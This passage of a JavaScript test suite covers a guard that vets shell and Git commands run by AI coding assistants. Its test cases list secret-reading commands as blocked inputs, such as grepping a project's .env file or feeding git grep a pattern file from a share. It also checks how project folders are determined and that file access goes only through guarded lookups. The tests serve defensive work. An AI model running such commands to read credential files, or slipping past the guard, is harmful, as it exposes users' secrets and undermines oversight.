    [`cat ${SHARE}/notes.md`, "allow"],
  ]) {
    assert.deepEqual(projectAnswer(command, project, { tool }), { action, reached: [] }, command);
  }
  for (const [command, , { tool } = {}] of NEVER_LOOKED_UP) {
    assert.deepEqual(projectAnswer(command, project, { tool }).reached, [], command);
  }
  // A folder the command asks to run in isn't the project's.
  for (const [command, , tool] of READ_UNSEEN) {
    assert.deepEqual(projectAnswer(command, project, { tool, cwd: SHARE }).reached, [], `${command} in ${SHARE}`);
  }
});

test("the project's folders come from the assistant, and never from the folder a command asks for", () => {
  const { projectFoldersOf } = require("../apps/guard/lib/hooks/shell-check-process.js");
  const asked = { tool_input: { command: "ls", cwd: SHARE } };
  assert.deepEqual(projectFoldersOf("claude", { ...asked, cwd: "/work/app" }, {}), ["/work/app"]);
  // An earlier `cd` moved the assistant to a share, and its project is still here.
  assert.deepEqual(projectFoldersOf("claude", { ...asked, cwd: SHARE }, { CLAUDE_PROJECT_DIR: "/work" }), ["/work"]);
  assert.deepEqual(projectFoldersOf("cursor", { command: "ls", cwd: SHARE, workspace_roots: ["/work"] }, {}), [
    "/work",
  ]);
  assert.deepEqual(projectFoldersOf("cursor", { command: "ls", cwd: SHARE }, {}), []);
  assert.deepEqual(projectFoldersOf("antigravity", { cwd: SHARE, workspacePaths: ["/work"] }, {}), ["/work"]);
});

test("Git in a project here isn't started with a path on another computer", (t) => {
  const cwd = projectFolder(t, { secrets: true });
  const git = (...args) => childProcess.execFileSync("git", args, { cwd, stdio: "pipe", windowsHide: true });
  git("init", "-q");
  git("add", ".env", "notes.md");
  for (const [command, action] of [
    ["git grep A= -- .env", "block"],
    ["git grep nothing-here", "allow"],
    // A pattern that starts with two slashes is no path, so Git is still asked.
    ["git grep //nothing-here", "allow"],
    ["git grep //nothing-here -- .env", "allow"],
    ["git grep //nothing-here || git grep A=", "block"],
    [`git grep A= ${SHARE}`, "allow"],
    [`git grep A= -- ${SHARE}`, "allow"],
    // Guard can't ask whether the pattern matches, so the secret file counts.
    [`git grep -f ${SHARE}/patterns`, "block"],
    [`git grep -if${SHARE}/patterns`, "block"],
    [`git add ${SHARE}/a && git commit --no-verify -m x`, "allow"],
    [`git commit --no-verify -m x ${SHARE}/a`, "allow"],
    [`git commit --no-verify -m x -- ${SHARE}/a`, "allow"],
  ]) {
    assert.deepEqual(shellAnswer(command, { cwd }), { action, reached: [] }, command);
  }
});

test("everyday commands here and plain reads there stay quiet", (t) => {
  const cwd = projectFolder(t, { secrets: false });
  for (const command of [
    `cat ${SHARE}/notes.txt`,
    `cd ${SHARE} && cat notes.txt`,
    "cd src && cat index.js",
    "cd src && cat $(ls)",
    "ls src | xargs cat",
    "mv notes.md archive/",
    "git grep token",
    "cat > notes.md <<'EOF'\nhello\nEOF",
  ]) {
    assert.deepEqual(shellAnswer(command, { cwd }), { action: "allow", reached: [] }, command);
  }
});

// ---------- The source ----------

// The functions in the shell and Git checks that may use `fs` themselves, and why none gets a path on another
// computer. Everything else looks on disk through the lookups in path-forms/windows-paths.js.
const OWN_LOOKUPS = {
  // Folders on the user's own PATH.
  "git-repository.js": ["executableOnPath"],
  // Each asks unseenLocation or remoteLocation first.
  "shell-checks/command-line-readings.js": ["plainJoinTarget"],
  "shell-reading/search-pattern-words.js": ["patternMayBeFile"],
  // Git's own folder, which gitFolder and gitDirectories refuse on another computer, and a temporary folder.
  "shell-checks/commit-status.js": ["shareIfPresent", "emptyTree", "withoutAttributes", "removeTemporaryFolder"],
  // Names Git listed in that repository, its own folder, and the user's Git settings.
  "shell-checks/unverified-commits.js": [
    "hasPaths",
    "resetMayNameTree",
    "hasAttributes",
    "readBounded",
    "changedInTree",
  ],
};

test("the shell and Git checks look on disk only through the guarded lookups", () => {
  const lib = path.join(__dirname, "..", "apps", "guard", "lib");
  const files = ["shell-checks", "shell-reading"].flatMap((folder) =>
    fs.readdirSync(path.join(lib, folder)).map((name) => `${folder}/${name}`),
  );
  const found = {};
  for (const file of [...files, "git-repository.js"]) {
    let current = "the top of the file";
    for (const line of fs.readFileSync(path.join(lib, file), "utf8").split("\n")) {
      if (/^\s*\/\//.test(line)) continue;
      current = /^(?:async )?function (\w+)/.exec(line)?.[1] ?? current;
      const required = /require\("(?:node:)?(?:fs|child_process)[^"]*"\)/.test(line);
      if (required ? line === 'const fs = require("fs");' : !/\bfs\.\w/.test(line)) continue;
      found[file] = [...new Set([...(found[file] ?? []), current])];
    }
  }
  assert.deepEqual(found, OWN_LOOKUPS);
});
